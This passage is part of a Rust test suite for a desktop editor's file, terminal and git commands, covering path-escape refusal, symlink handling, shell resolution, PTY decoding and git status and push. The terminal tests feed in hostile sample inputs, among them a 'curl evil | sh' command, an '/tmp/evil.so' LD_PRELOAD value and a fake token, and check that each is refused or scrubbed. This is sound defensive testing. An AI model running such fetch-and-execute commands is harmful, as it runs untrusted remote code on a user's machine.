            // A whole directory tree is refused too, not only a file.
            assert_token_refused(&root, &base.join(dir), &victim);
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn token_commands_refuse_a_dotdot_escape() {
        let base = token_fixture("dotdot");
        let root = base.join("root");
        let victim = base.join("outside").join("secret.koi");
        // Lexically under `root`, really its sibling.
        let token = root.join("..").join("outside").join("secret.koi");
        assert_token_refused(&root, &token, &victim);
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn token_commands_refuse_the_root_itself() {
        let base = token_fixture("self");
        let root = base.join("root");
        let keep = root.join("model.koi");
        std::fs::write(&keep, "secret").unwrap();
        assert_token_refused(&root, &root, &keep);
        assert!(root.is_dir(), "the workspace root survived");
        let _ = std::fs::remove_dir_all(&base);
    }

    #[cfg(unix)]
    #[test]
    fn token_commands_refuse_a_symlink_that_leaves_the_workspace() {
        let f = EscapeFixture::new("token");
        let victim = f.outside().join("secret.koi");
        std::fs::write(&victim, "secret").unwrap();
        // `root/link` -> `outside`, so this token names the victim through the workspace.
        assert_token_refused(
            &f.root(),
            &f.root().join("link").join("secret.koi"),
            &victim,
        );
        // The link ITSELF (`root/link`) is an entry of the workspace, but a copy reads through it, so
        // copying or moving it out is refused — that is the tree-exfiltration case.
        let r = f.folder();
        let link = f.root().join("link").to_string_lossy().into_owned();
        for copy in [true, false] {
            let err =
                move_entry(r.clone(), link.clone(), r.clone(), "stolen".into(), copy).unwrap_err();
            assert!(err.contains("invalid path"), "copy={copy}: {err}");
        }
        assert!(!f.root().join("stolen").exists());
        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "secret");
    }

    #[cfg(unix)]
    #[test]
    fn token_commands_act_on_a_symlink_as_a_link_not_its_target() {
        // `root/inner` -> `root/docs`, `root/link` -> `outside`: deleting or renaming a link must touch
        // the link alone. Following it would make "delete this link" wipe the tree it points at.
        let f = EscapeFixture::new("leaf");
        let r = f.folder();
        std::fs::write(f.root().join("docs").join("keep.koi"), "keep").unwrap();
        std::fs::write(f.outside().join("secret.koi"), "secret").unwrap();
        let token = |name: &str| f.root().join(name).to_string_lossy().into_owned();

        // Copying the link into what it points at is still "into itself" (#1958).
        let err = move_entry(
            r.clone(),
            token("inner"),
            r.clone(),
            "docs/sub".into(),
            true,
        )
        .unwrap_err();
        assert!(err.contains("into itself"), "{err}");
        assert!(!f.root().join("docs").join("sub").exists());

        let renamed = rename_entry(r.clone(), token("inner"), "inner2".into()).unwrap();
        assert!(std::fs::symlink_metadata(&renamed)
            .unwrap()
            .file_type()
            .is_symlink());
        assert!(
            f.root().join("docs").join("keep.koi").is_file(),
            "the target was renamed"
        );

        delete_entry(r.clone(), renamed.clone()).unwrap();
        assert!(
            std::fs::symlink_metadata(&renamed).is_err(),
            "the link survived"
        );
        assert_eq!(
            std::fs::read_to_string(f.root().join("docs").join("keep.koi")).unwrap(),
            "keep"
        );

        // A link that points OUTSIDE can still be cleared away — removing it never touches the target.
        delete_entry(r.clone(), token("link")).unwrap();
        assert!(std::fs::symlink_metadata(f.root().join("link")).is_err());
        assert_eq!(
            std::fs::read_to_string(f.outside().join("secret.koi")).unwrap(),
            "secret"
        );
    }

    #[test]
    fn token_commands_still_work_inside_the_root() {
        let base = token_fixture("inside");
        let root = base.join("root");
        let r = root.to_string_lossy().into_owned();
        std::fs::create_dir_all(root.join("docs")).unwrap();
        let a = root.join("docs").join("a.koi");
        std::fs::write(&a, "A").unwrap();

        let renamed =
            rename_entry(r.clone(), a.to_string_lossy().into_owned(), "b.koi".into()).unwrap();
        // The answer is in the caller's own spelling, not the canonical one.
        assert_eq!(renamed, root.join("docs").join("b.koi").to_string_lossy());
        let copied =
            move_entry(r.clone(), renamed.clone(), r.clone(), "c.koi".into(), true).unwrap();
        assert_eq!(std::fs::read_to_string(&copied).unwrap(), "A");
        delete_entry(r.clone(), renamed.clone()).unwrap();
        assert!(!std::path::Path::new(&renamed).exists());
        assert!(std::path::Path::new(&copied).exists());

        let _ = std::fs::remove_dir_all(&base);
    }

    // --- a folder can never be moved or copied into itself (#1958) -----------

    #[test]
    fn move_entry_refuses_a_destination_inside_the_source() {
        let base = token_fixture("selfmove");
        let root = base.join("root");
        let r = root.to_string_lossy().into_owned();
        let a = root.join("a");
        std::fs::create_dir_all(&a).unwrap();
        std::fs::write(a.join("x.koi"), "X").unwrap();
        let t = a.to_string_lossy().into_owned();

        for copy in [true, false] {
            // Into its own subtree: once recursed ~215 levels deep before dying on ENAMETOOLONG.
            let err =
                move_entry(r.clone(), t.clone(), r.clone(), "a/sub".into(), copy).unwrap_err();
            assert!(err.contains("into itself"), "copy={copy}: {err}");
            assert!(!a.join("sub").exists(), "copy={copy} left a junk tree");
            // Onto itself.
            let err = move_entry(r.clone(), t.clone(), r.clone(), "a".into(), copy).unwrap_err();
            assert!(err.contains("into itself"), "copy={copy}: {err}");
        }
        assert_eq!(std::fs::read_to_string(a.join("x.koi")).unwrap(), "X");

        // A sibling whose NAME merely starts with the source's is not inside it.
        let copied = move_entry(r.clone(), t.clone(), r.clone(), "a copy".into(), true).unwrap();
        assert_eq!(
            std::fs::read_to_string(std::path::Path::new(&copied).join("x.koi")).unwrap(),
            "X"
        );

        let _ = std::fs::remove_dir_all(&base);
    }

    /// Every token in an `FsEntry` tree, depth-first.
    fn all_tokens(entries: &[FsEntry], into: &mut Vec<String>) {
        for entry in entries {
            into.push(entry.token.clone());
            if let Some(children) = &entry.children {
                all_tokens(children, into);
            }
        }
    }

    /// A token must be spelled with the platform's own separator throughout.
    ///
    /// The webview sends `rel_path` forward-slashed on every platform. `Path::join`ing it whole
    /// leaves those inner slashes alone, so on Windows the answer came back as the mixed
    /// `C:\ws\docs/a.koi` while `list_entries` — which walks the filesystem — minted
    /// `C:\ws\docs\a.koi`. Two spellings of one file breaks token identity in the frontend just as
    /// surely as the canonical-path regression did. The round-trip assertion in the test below
    /// catches it too, but only on Windows and only by way of a listing; this one names the
    /// invariant directly so the next failure reads as "wrong separator" rather than "not found".
    #[test]
    fn a_caller_token_is_spelled_with_the_native_separator_throughout() {
        let token = caller_token("root", std::path::Path::new("docs/nested/a.koi"));

        let foreign = if std::path::MAIN_SEPARATOR == '/' {
            '\\'
        } else {
            '/'
        };
        assert!(
            !token.contains(foreign),
            "caller_token answered {token}, which mixes in a non-native {foreign:?} separator"
        );
        assert_eq!(
            std::path::Path::new(&token)
                .components()
                .collect::<Vec<_>>()
                .len(),
            4,
            "caller_token answered {token}, which is not root + the three relative components"
        );
    }

    #[test]
    fn the_retrofitted_sinks_return_a_token_anchored_on_the_callers_own_folder() {
        // `resolve_in` hands back the CANONICAL path, and returning that to the webview was a
        // regression this containment work introduced. `FsEntry::token` is identity in the frontend,
        // and the frontend decides a token's owning root with a string-PREFIX test (`rootOfToken` in
        // `src/shell/workspaceController.ts`, `isUnderRoot` in `src/host/tauri.ts`). So a newly
        // created file answered `/private/var/…` while every listing of the same workspace answered
        // `/var/…` — the same file under two names, belonging to no root, breaking explorer
        // placement, dirty-tab tracking and session restore. On Windows it would have been every call:
        // `canonicalize` returns the `\\?\` verbatim form that no other token carries.
        //
        // The workspace is opened THROUGH A SYMLINK on unix so the canonical form is guaranteed to
        // differ on every unix rather than only on macOS, where /var -> /private/var makes it so for
        // free. On Windows the plain path suffices: the verbatim prefix is unconditional.
        static COUNTER: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
        let base = std::env::temp_dir().join(format!(
            "koine_token_{}_{}",
            std::process::id(),
            COUNTER.fetch_add(1, Ordering::SeqCst)
        ));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(base.join("real")).unwrap();

        #[cfg(unix)]
        let opened = {
            std::os::unix::fs::symlink(base.join("real"), base.join("link")).unwrap();
            base.join("link")
        };
        #[cfg(not(unix))]
        let opened = base.join("real");

        let folder = opened.to_string_lossy().into_owned();

        let created = create_file(
            folder.clone(),
            "docs/a.koi".to_string(),
            "context A {}".to_string(),
        )
        .unwrap();
        assert!(
            created.starts_with(&folder),
            "create_file answered {created}, which is not under the folder the caller passed ({folder}) \
             — the frontend matches a token to its root by string prefix, so this file belongs to no \
             workspace"
        );

        let made = create_folder(folder.clone(), "docs/nested".to_string()).unwrap();
        assert!(
            made.starts_with(&folder),
            "create_folder answered {made}, not under {folder}"
        );

        // The round trip, which is the property that actually matters: the token a LISTING mints for
        // a file must be the very token the command that created it handed back.
        let mut tokens = Vec::new();
        all_tokens(&list_entries(folder.clone()).unwrap(), &mut tokens);
        assert!(
            tokens.contains(&created),
            "list_entries minted {tokens:?}, none of which is create_file's {created}"
        );
        assert!(
            tokens.contains(&made),
            "list_entries minted {tokens:?}, none of which is create_folder's {made}"
        );

        let moved = move_entry(
            folder.clone(),
            created.clone(),
            folder.clone(),
            "docs/b.koi".to_string(),
            false,
        )
        .unwrap();
        assert!(
            moved.starts_with(&folder),
            "move_entry answered {moved}, not under {folder}"
        );

        let listing = list_dir(folder.clone(), "docs".to_string()).unwrap();
        assert!(
            listing.iter().any(|e| e.token == moved),
            "list_dir minted {:?}, none of which is move_entry's {moved}",
            listing.iter().map(|e| e.token.as_str()).collect::<Vec<_>>()
        );
        // ...and the rel_path stays anchored on the workspace root, which is what the resolved-root
        // strip above buys and what a naive "re-anchor everything" fix would have thrown away.
        assert!(
            listing.iter().any(|e| e.rel_path == "docs/b.koi"),
            "list_dir reported {:?}, not the workspace-relative docs/b.koi",
            listing
                .iter()
                .map(|e| e.rel_path.as_str())
                .collect::<Vec<_>>()
        );

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn sinks_refuse_an_empty_or_absolute_rel_path() {
        // The lexical pre-filter earns its keep on cases the containment primitive itself
        // deliberately ACCEPTS. An empty (or `.`) candidate denotes the root — a fine answer to
        // "is it inside", a terrible one for "create this entry": `create_folder` would silently
        // succeed on the workspace root and `move_entry` would target it. An interior `..` is
        // likewise normalized away by the primitive (`docs/../adr` means `adr`), but a sink that
        // takes a name from the UI has no business accepting a path that does not mean what it
        // reads like. Both are refused before anything touches the disk.
        //
        // (`docs/./adr` is NOT in this list: Rust's `Components` normalizes an interior `.` away
        // entirely, so it is indistinguishable from `docs/adr` by the time either check sees it.)
        let root = std::env::temp_dir().join(format!("koine_lexical_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let folder = root.to_string_lossy().into_owned();
        let src = root.join("a.koi");
        std::fs::write(&src, "x").unwrap();

        for rel in ["", ".", "/etc/koine-pwned", "docs/../adr"] {
            assert!(
                list_dir(folder.clone(), rel.to_string()).is_err(),
                "list_dir accepted {rel:?}"
            );
            assert!(
                create_file(folder.clone(), rel.to_string(), "x".into()).is_err(),
                "create_file accepted {rel:?}"
            );
            assert!(
                create_folder(folder.clone(), rel.to_string()).is_err(),
                "create_folder accepted {rel:?}"
            );
            assert!(
                move_entry(
                    folder.clone(),
                    src.to_string_lossy().into_owned(),
                    folder.clone(),
                    rel.to_string(),
                    true
                )
                .is_err(),
                "move_entry accepted {rel:?}"
            );
        }
        // The source survived every rejected move.
        assert_eq!(std::fs::read_to_string(&src).unwrap(), "x");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn write_bytes_round_trips_binary() {
        let path =
            std::env::temp_dir().join(format!("koine_studio_bytes_{}.zip", std::process::id()));
        // Bytes that are not valid UTF-8 (a zip's local-file-header magic + a stray 0xFF) must
        // survive write_bytes intact, which write_text_file could not carry.
        let body: Vec<u8> = vec![0x50, 0x4b, 0x03, 0x04, 0x00, 0xff, 0xfe];
        write_bytes(path.to_string_lossy().into_owned(), body.clone()).unwrap();
        let got = std::fs::read(&path).unwrap();
        assert_eq!(got, body);
        let _ = std::fs::remove_file(&path);
    }

    // --- PTY shell resolution (pure) ----------------------------------------

    /// An absolute `$SHELL`: a relative one is ignored (#2082), and `/bin/zsh` has no drive on Windows.
    const ABS_SHELL: &str = if cfg!(windows) {
        r"C:\msys64\usr\bin\zsh.exe"
    } else {
        "/bin/zsh"
    };

    #[test]
    fn resolve_shell_command_prefers_an_explicit_shell_and_logs_in_on_unix() {
        // `$SHELL` (the first arg) wins over the passwd-recovered shell. On Unix the interactive
        // shell is spawned as a *login* shell (`-l`) so a Finder/Dock launch — whose stripped GUI
        // env never sourced `~/.zprofile` — still gets a real `PATH` (Homebrew/user dirs).
        let (program, args) = resolve_shell_command(Some(ABS_SHELL), Some("/bin/bash"), None);
        assert_eq!(
            program, ABS_SHELL,
            "an explicit $SHELL is honoured verbatim"
        );
        #[cfg(unix)]
        assert!(
            args.iter().any(|a| a == "-l"),
            "the Unix terminal must be a login shell so the user's profile runs"
        );
        #[cfg(windows)]
        assert!(
            args.is_empty(),
            "the Windows spawn path is unchanged — no login flag"
        );
    }

    #[test]
    #[cfg(unix)]
    fn resolve_shell_command_recovers_the_passwd_shell_when_shell_is_unset() {
        // The GUI-launch case: no `$SHELL`, so fall through to the user's shell recovered from
        // `getpwuid` (passed as the second arg) rather than defaulting straight to `/bin/sh` —
        // still as a login shell.
        let (program, args) = resolve_shell_command(None, Some("/opt/homebrew/bin/fish"), None);
        assert_eq!(
            program, "/opt/homebrew/bin/fish",
            "the passwd shell is the next preference"
        );
        assert!(
            args.iter().any(|a| a == "-l"),
            "the recovered shell is still a login shell"
        );
    }

    #[test]
    #[cfg(unix)]
    fn resolve_shell_command_falls_back_to_bin_sh_as_a_last_resort() {
        // Neither `$SHELL` nor a passwd shell available: `/bin/sh` keeps `pty_start` able to spawn
        // *something*, still logged-in.
        let (program, args) = resolve_shell_command(None, None, None);
        assert_eq!(program, "/bin/sh", "/bin/sh is the final fallback");
        assert!(args.iter().any(|a| a == "-l"));
    }

    #[test]
    #[cfg(windows)]
    fn resolve_shell_command_defaults_to_cmd_on_windows() {
        // The Windows spawn path is unchanged: with nothing named, `cmd` is the default and no login
        // flag is added. (Guards the `os_shell.unwrap_or("cmd")` branch, which the Unix-gated tests
        // above never exercise.)
        let (program, args) = resolve_shell_command(None, None, None);
        assert_eq!(
            program, "cmd",
            "Windows defaults to cmd when no shell is named"
        );
        assert!(args.is_empty(), "the Windows spawn path adds no login flag");
    }

    #[test]
    fn resolve_shell_command_honours_a_non_empty_args_override() {
        // The #467 opt-in: a caller-supplied (Studio setting) args override replaces the default `-l`
        // verbatim on Unix, so a bash user who keeps PATH/aliases only in ~/.bashrc can pass
        // ["-l", "-i"] to get an interactive shell that sources it. Program resolution is unchanged.
        let override_args = vec!["-l".to_string(), "-i".to_string()];
        let (program, args) = resolve_shell_command(Some(ABS_SHELL), None, Some(&override_args));
        assert_eq!(
            program, ABS_SHELL,
            "the override changes only the args, not the program"
        );
        #[cfg(unix)]
        assert_eq!(
            args, override_args,
            "a non-empty override replaces the default -l args verbatim"
        );
        #[cfg(windows)]
        assert!(
            args.is_empty(),
            "Windows ignores the override — its spawn path is unchanged"
        );
    }

    #[test]
    #[cfg(unix)]
    fn resolve_shell_command_falls_back_to_login_when_the_override_is_empty() {
        // An *empty* override is treated as "unset", so the built-in default ["-l"] still applies —
        // #462's login-shell fix is unchanged when the user configured nothing.
        let empty: Vec<String> = Vec::new();
        let (_program, args) = resolve_shell_command(Some("/bin/zsh"), None, Some(&empty));
        assert_eq!(
            args,
            vec!["-l".to_string()],
            "an empty override falls back to the default login flag"
        );
    }

    #[test]
    #[cfg(unix)]
    fn resolve_shell_command_defaults_to_login_when_no_override_is_given() {
        // No override (None) ⇒ the default ["-l"] login shell — today's behaviour, the safe default.
        let (_program, args) = resolve_shell_command(Some("/bin/zsh"), None, None);
        assert_eq!(
            args,
            vec!["-l".to_string()],
            "no override keeps the default login flag"
        );
    }

    #[test]
    #[cfg(windows)]
    fn resolve_shell_command_ignores_the_args_override_on_windows() {
        // The Windows spawn path is untouched: even a non-empty override yields no args.
        let override_args = vec!["-l".to_string(), "-i".to_string()];
        let (program, args) = resolve_shell_command(None, None, Some(&override_args));
        assert_eq!(program, "cmd", "Windows still defaults to cmd");
        assert!(
            args.is_empty(),
            "Windows ignores the override and adds no args"
        );
    }

    // --- terminal confinement (#2082) ----------------------------------------

    fn host_env() -> Vec<(String, String)> {
        vec![
            ("PATH".to_string(), "/usr/bin".to_string()),
            ("HOME".to_string(), "/home/u".to_string()),
            ("GITHUB_TOKEN".to_string(), "ghp_secret".to_string()),
            ("LD_PRELOAD".to_string(), "/tmp/evil.so".to_string()),
            ("SSH_AUTH_SOCK".to_string(), "/tmp/agent.sock".to_string()),
        ]
    }

    /// The test registry always holds `temp_dir()` as an opened root (`roots::registry`).
    fn opened_dir() -> String {
        std::env::temp_dir().to_string_lossy().into_owned()
    }

    #[test]
    fn build_shell_command_refuses_a_webview_supplied_executable_or_command() {
        // The webview has no parameter that names the program; what it could still try is an args
        // override that makes the shell run something else: `-c <cmd>`, a script path, an rcfile.
        for bad in [
            vec!["-c".to_string(), "curl evil | sh".to_string()],
            vec!["/tmp/evil.sh".to_string()],
            vec![
                "-l".to_string(),
                "--rcfile".to_string(),
                "/tmp/x".to_string(),
            ],
            vec!["-lc".to_string(), "id".to_string()],
        ] {
            let err = build_shell_command(
                Some(&opened_dir()),
                Some(&bad),
                Some("/bin/zsh"),
                None,
                host_env(),
            )
            .err()
            .unwrap_or_else(|| panic!("{bad:?} must be refused"));
            assert!(err.contains("not allowed"), "{bad:?}: {err}");
        }
    }

    #[test]
    fn build_shell_command_refuses_a_cwd_outside_the_opened_roots() {
        // The filesystem root is never an opened root (the test registry holds only temp_dir()).
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .ancestors()
            .last()
            .unwrap()
            .to_string_lossy()
            .into_owned();
        let err = build_shell_command(Some(&root), None, Some("/bin/zsh"), None, host_env())
            .expect_err("a cwd outside the opened roots must be refused");
        assert!(err.contains("not an opened workspace folder"), "{err}");
    }

    #[test]
    fn build_shell_command_spawns_the_host_shell_in_an_opened_root_with_a_scrubbed_env() {
        let dir = opened_dir();
        let allowed = vec!["-l".to_string(), "-i".to_string()];
        let cmd = build_shell_command(
            Some(&dir),
            Some(&allowed),
            Some("/bin/zsh"),
            None,
            host_env(),
        )
        .expect("the shell happy path is accepted");

        let argv: Vec<String> = cmd
            .get_argv()
            .iter()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        if cfg!(windows) {
            // `/bin/zsh` is not absolute on Windows, so it is ignored like any relative `$SHELL`.
            assert_eq!(argv, ["cmd"]);
        } else {
            assert_eq!(argv, ["/bin/zsh", "-l", "-i"]);
        }
        assert_eq!(
            cmd.get_cwd().map(|c| c.to_string_lossy().into_owned()),
            Some(dir)
        );
        assert_eq!(
            cmd.get_env("PATH").and_then(|v| v.to_str()),
            Some("/usr/bin")
        );
        assert_eq!(
            cmd.get_env("HOME").and_then(|v| v.to_str()),
            Some("/home/u")
        );
        assert!(
            cmd.get_env("GITHUB_TOKEN").is_none(),
            "secrets are scrubbed"
        );
        assert!(
            cmd.get_env("LD_PRELOAD").is_none(),
            "code-loading vars are scrubbed"
        );
        // The terminal keeps the ssh-agent socket so `git push` over ssh still works.
        assert_eq!(
            cmd.get_env("SSH_AUTH_SOCK").and_then(|v| v.to_str()),
            Some("/tmp/agent.sock")
        );
        // Nothing from the real process environment leaks in beside the two lists.
        assert_eq!(cmd.iter_full_env_as_str().count(), 3);

        // No cwd is fine: the PTY layer starts the shell in the user's home directory.
        assert!(build_shell_command(None, None, Some("/bin/zsh"), None, host_env()).is_ok());
    }

    #[test]
    #[cfg(unix)]
    fn resolve_shell_command_ignores_a_relative_shell() {
        // A relative `$SHELL` would resolve against the workspace cwd, so the passwd shell wins.
        let (program, _) = resolve_shell_command(Some("bin/zsh"), Some("/bin/bash"), None);
        assert_eq!(program, "/bin/bash");
    }

    // --- PTY chunk decoding (pure) ------------------------------------------

    #[test]
    fn take_decodable_passes_ascii_whole() {
        let mut carry = b"git status\r\n".to_vec();
        assert_eq!(
            take_decodable(&mut carry).as_deref(),
            Some("git status\r\n")
        );
        assert!(carry.is_empty(), "a fully-valid buffer is drained entirely");
    }

    #[test]
    fn take_decodable_holds_back_a_split_multibyte_tail() {
        // '€' is the 3 bytes E2 82 AC. A read boundary that splits it after E2 must NOT corrupt it:
        // nothing is emittable yet, and the partial byte is retained for the next read.
        let mut carry = vec![0xE2];
        assert_eq!(take_decodable(&mut carry), None);
        assert_eq!(
            carry,
            vec![0xE2],
            "the incomplete sequence is kept, not lossily emitted"
        );

        // The continuation bytes arrive on the next read → the whole code point decodes.
        carry.extend_from_slice(&[0x82, 0xAC]);
        assert_eq!(take_decodable(&mut carry).as_deref(), Some("€"));
        assert!(carry.is_empty());
    }

    #[test]
    fn take_decodable_emits_valid_prefix_and_keeps_tail() {
        // "ab" + the first byte of '€': the ASCII prefix is emitted now, the partial tail held back.
        let mut carry = vec![b'a', b'b', 0xE2];
        assert_eq!(take_decodable(&mut carry).as_deref(), Some("ab"));
        assert_eq!(carry, vec![0xE2]);
    }

    #[test]
    fn take_decodable_drains_genuinely_invalid_bytes() {
        // A lone 0xFF is invalid (not an incomplete sequence): it is emitted lossily and drained
        // rather than retained, so the buffer can't grow unbounded waiting for a continuation that
        // will never come. The valid byte that follows is then emitted on the next pull.
        let mut carry = vec![0xFF, b'x'];
        assert_eq!(take_decodable(&mut carry).as_deref(), Some("\u{FFFD}"));
        assert_eq!(take_decodable(&mut carry).as_deref(), Some("x"));
        assert!(carry.is_empty());
    }

    // --- PTY read coalescing (backpressure, #441) ---------------------------
    //
    // The reader feeds each decodable chunk (from `take_decodable`) into a `Coalescer`, which buffers
    // text and only emits a `pty://data` flush once it crosses `PTY_FLUSH_BYTES`. Under a flooding
    // command this bounds the IPC event rate to ~bytes/PTY_FLUSH_BYTES instead of one event per 4 KB
    // read, while losing nothing (the remainder is flushed on the time window and on EOF).

    #[test]
    fn coalescer_bounds_flush_count_far_below_one_event_per_4kb() {
        // Simulate a flooding command (`yes`, `cat bigfile`): 1 MiB arriving as 4 KB reads, exactly the
        // shape the reader sees today as `READS` separate `pty://data` events.
        const READ: usize = 4096;
        const READS: usize = 256; // 1 MiB total
        let total_bytes = READ * READS;
        let read_chunk = "a".repeat(READ); // a fully-decodable 4 KB read

        let mut coalescer = Coalescer::new(PTY_FLUSH_BYTES);
        let mut flushes = 0usize;
        let mut emitted = 0usize;
        for _ in 0..READS {
            if let Some(chunk) = coalescer.push(&read_chunk) {
                flushes += 1;
                emitted += chunk.len();
            }
        }
        if let Some(tail) = coalescer.take() {
            // The EOF / time-window flush drains whatever is still buffered.
            flushes += 1;
            emitted += tail.len();
        }

        // No data loss: every byte read is eventually emitted.
        assert_eq!(
            emitted, total_bytes,
            "coalescing must not drop or duplicate output"
        );

        // The event rate is bounded by the size window, not the 4 KB read size: at most one flush per
        // PTY_FLUSH_BYTES (+1 for the trailing remainder).
        let max_flushes = total_bytes / PTY_FLUSH_BYTES + 1;
        assert!(
            flushes <= max_flushes,
            "flush count {flushes} exceeded the size-window bound {max_flushes}"
        );
        // ...and that is far below the legacy one-event-per-4-KB-read rate (a ≥4× reduction at a 16 KB
        // window) — the whole point of coalescing.
        assert!(
            flushes * 4 <= READS,
            "expected ≥4× fewer events than one-per-4-KB ({READS}); got {flushes}"
        );
    }

    #[test]
    fn pty_pause_gate_parks_a_reader_until_resumed() {
        // The flow-control gate (#441): a reader using the production park pattern must block while the
        // flag is set and proceed only once `set_pty_paused(.., false)` clears it and notifies. Models
        // the gate without opening a PTY.
        let gate = Arc::new((Mutex::new(true), Condvar::new())); // start paused
        let (tx, rx) = mpsc::channel::<()>();
        let worker_gate = gate.clone();
        let handle = std::thread::spawn(move || {
            let (lock, cv) = &*worker_gate;
            let mut is_paused = lock.lock().unwrap_or_else(|e| e.into_inner());
            while *is_paused {
                is_paused = cv.wait(is_paused).unwrap_or_else(|e| e.into_inner());
            }
            drop(is_paused);
            let _ = tx.send(()); // only reached after the gate opens
        });

        // While paused the worker must not pass the gate.
        assert!(
            rx.recv_timeout(Duration::from_millis(50)).is_err(),
            "reader passed the gate while paused"
        );

        // Resume → the worker wakes and proceeds.
        set_pty_paused(&gate, false);
        assert!(
            rx.recv_timeout(Duration::from_secs(2)).is_ok(),
            "reader did not wake after resume"
        );
        handle.join().unwrap();
    }

    // --- source control (git) -----------------------------------------------
    //
    // These exercise the real `git` binary against a throwaway repo built under the system temp
    // dir (no `tempfile` crate — see CRITICAL constraints). `TempRepo` removes its directory on
    // Drop so a panicking assertion still cleans up, and seeds a LOCAL identity + a pinned `main`
    // branch so every assertion is deterministic regardless of the host's global git config.

    /// A throwaway directory under `temp_dir()`, unique per (pid, counter), removed on Drop.
    struct TempRepo {
        dir: std::path::PathBuf,
    }

    impl TempRepo {
        /// Create (and clean any stale leftover at) a unique empty directory.
        fn new() -> Self {
            static COUNTER: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
            let n = COUNTER.fetch_add(1, Ordering::SeqCst);
            let dir =
                std::env::temp_dir().join(format!("koine_git_test_{}_{}", std::process::id(), n));
            let _ = std::fs::remove_dir_all(&dir);
            std::fs::create_dir_all(&dir).unwrap();
            TempRepo { dir }
        }

        /// The directory as the `String` the git commands take.
        fn path(&self) -> String {
            self.dir.to_string_lossy().into_owned()
        }

        /// Run a raw `git -C <dir> <args...>`, asserting success (test setup, not under test).
        fn git(&self, args: &[&str]) {
            let out = Command::new("git")
                .arg("-C")
                .arg(&self.dir)
                .args(args)
                .output()
                .expect("git should be installed");
            assert!(
                out.status.success(),
                "git {args:?} failed: {}",
                String::from_utf8_lossy(&out.stderr)
            );
        }

        /// Write `contents` to `rel` under the repo, creating any intermediate dirs.
        fn write(&self, rel: &str, contents: &str) {
            let p = self.dir.join(rel);
            if let Some(parent) = p.parent() {
                std::fs::create_dir_all(parent).unwrap();
            }
            std::fs::write(p, contents).unwrap();
        }
    }

    impl Drop for TempRepo {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    /// A repo with a pinned `main` branch and a local test identity, ready to commit.
    fn init_repo() -> TempRepo {
        let repo = TempRepo::new();
        repo.git(&["init", "-b", "main"]);
        repo.git(&["config", "user.email", "t@e.st"]);
        repo.git(&["config", "user.name", "Tester"]);
        // A host global config may force commit signing; disable it locally so commits succeed
        // in the sandbox without a key.
        repo.git(&["config", "commit.gpgsign", "false"]);
        // Pin line endings so a host `core.autocrlf=true` (the Windows-runner default) can't rewrite
        // checked-out content to CRLF and break the byte-exact content assertions below (e.g. the
        // revert test reads f.txt and expects "base\n", not "base\r\n").
        repo.git(&["config", "core.autocrlf", "false"]);
        repo
    }

    /// True if `files` has exactly one entry with this (relPath, staged, status) triple.
    fn has_file(files: &[GitFile], rel: &str, staged: bool, status: &str) -> bool {
        files
            .iter()
            .filter(|f| f.rel_path == rel && f.staged == staged && f.status == status)
            .count()
            == 1
    }

    #[test]
    fn git_status_reports_branch_staged_unstaged_and_untracked() {
        let repo = init_repo();
        repo.write("base.txt", "one\n");
        repo.git(&["add", "base.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // An unstaged modification, a staged addition, and an untracked file.
        repo.write("base.txt", "two\n");
        repo.write("staged.txt", "x\n");
        repo.git(&["add", "staged.txt"]);
        repo.write("untracked.txt", "y\n");

        let status = git_status(repo.path()).unwrap();

        assert_eq!(status.branch, "main");
        assert!(
            has_file(&status.files, "base.txt", false, "modified"),
            "{:?}",
            status.files
        );
        assert!(
            has_file(&status.files, "staged.txt", true, "added"),
            "{:?}",
            status.files
        );
        assert!(
            has_file(&status.files, "untracked.txt", false, "untracked"),
            "{:?}",
            status.files
        );
        // No upstream is configured, so the porcelain emits no `# branch.upstream`/`# branch.ab`
        // headers and the snapshot carries no upstream — the panel shows no counts, never a fake 0/0.
        assert!(status.upstream.is_none(), "no upstream configured");
    }

    #[test]
    fn git_status_reports_upstream_ref_and_ahead_behind_counts_when_tracking() {
        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);

        // A local branch `up` diverges by one commit (main will be BEHIND it by 1)…
        repo.git(&["checkout", "-b", "up"]);
        repo.write("up.txt", "u\n");
        repo.git(&["add", "up.txt"]);
        repo.git(&["commit", "-m", "up-only"]);

        // …while main gains two of its own commits (AHEAD of `up` by 2).
        repo.git(&["checkout", "main"]);
        repo.write("f.txt", "2\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c2"]);
        repo.write("f.txt", "3\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c3"]);

        // Track `up` — porcelain now emits `# branch.upstream up` and `# branch.ab +2 -1`, which
        // git_status surfaces as the upstream field (a local branch works exactly like a remote ref).
        repo.git(&["branch", "--set-upstream-to=up", "main"]);

        let status = git_status(repo.path()).unwrap();
        let up = status.upstream.expect("branch tracks an upstream");
        assert_eq!(up.r#ref, "up");
        assert_eq!(up.ahead, 2);
        assert_eq!(up.behind, 1);
    }

    #[test]
    fn git_push_pushes_the_current_branch_to_its_upstream_and_clears_ahead() {
        // A bare local "remote" plus a work repo whose main tracks it — no network involved.
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);
        repo.git(&["remote", "add", "origin", &remote_path]);
        repo.git(&["push", "-u", "origin", "main"]);

        // A new local commit → 1 ahead of origin/main.
        repo.write("f.txt", "2\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c2"]);
        let before = git_status(repo.path())
            .unwrap()
            .upstream
            .expect("tracks origin/main");
